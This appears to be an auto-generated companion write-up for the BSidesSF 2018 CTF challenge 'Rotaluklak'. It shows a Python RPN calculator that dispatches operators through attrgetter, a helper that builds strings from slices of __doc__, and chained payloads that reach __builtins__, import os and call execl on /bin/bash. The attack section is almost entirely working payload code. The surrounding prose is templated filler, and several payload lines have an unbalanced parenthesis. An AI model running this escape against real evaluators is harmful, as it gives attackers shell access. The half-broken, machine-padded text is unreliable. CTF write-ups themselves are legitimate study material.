# Rotaluklak (pwn)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F53B0A792E9E52D8`
> Repository: p4-team/ctf
> Original path: 2018-04-15-bsidessf/pwn_rotaluklak/README.md
> Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2018-04-15-bsidessf/pwn_rotaluklak/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** 2018 04 15 Bsidessf
**Difficulty:** 

## Description

Public 2018 04 15 bsidessf write-up for Rotaluklak (pwn).

## Concept

Public 2018 04 15 bsidessf write-up for Rotaluklak (pwn).

## Objective

Reproduce the documented solution for Rotaluklak (pwn) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

python, strings

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```python
multiply = operator.mul
    divide = operator.div
    idivide = operator.truediv
    add = operator.add
    subtract = operator.sub
    xor = operator.xor
    power = operator.pow
    wumbo = lambda _, x, y: int((str(x) + str(y)) * x)

    def evaluate(self, expr, debug=False):
        expr = expr.split()
        stack = []
        for token in expr:
            try:
                # If the token is a number, push it onto the stack.
                stack.append(int(token))
            except ValueError:
                # This is an operator call the appropriate function
                y = stack.pop()
                x = stack.pop()
                stack.append(operator.attrgetter(token)(self)(x, y))
        return stack[0]
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```python
def string_generator(payload):
    result = []
    c = Calculator()
    data = c.__doc__
    for character in payload:
        index = data.index(character)
        result.append((str(index), str(index + 1), "__doc__.__getslice__"))
    result.append(('add',) * (len(payload) - 1))
    return " ".join([" ".join([y for y in x]) for x in result])
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```python
string_generator("b")+' '+string_generator("__builtins__")+' 1 wumbo.func_globals.get  __setattr__ '
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```python
string_generator("b")+' '+string_generator("__builtins__")+' 1 wumbo.func_globals.get __setattr__ '+string_generator("os")+' 1 b.__import__')
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```python
string_generator("b")+' '+string_generator("__builtins__")+' 1 wumbo.func_globals.get  __setattr__ '+string_generator("s")+ ' '+string_generator("os")+' 1 b.__import__ __setattr__')
```

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

```python
string_generator("b")+' '+string_generator("__builtins__")+' 1 wumbo.func_globals.get  __setattr__ '+string_generator("s")+ ' '+string_generator("os")+' 1 b.__import__ __setattr__ '+ string_generator("/bin/bash") + ' ' + string_generator("x") + ' s.execl'
```

## Source

- Repository: `p4-team/ctf`
- Path: `2018-04-15-bsidessf/pwn_rotaluklak/README.md`
- Commit: `d7862e2c995fb04599a71f601d3fdababf52934b`
- URL: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2018-04-15-bsidessf/pwn_rotaluklak/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
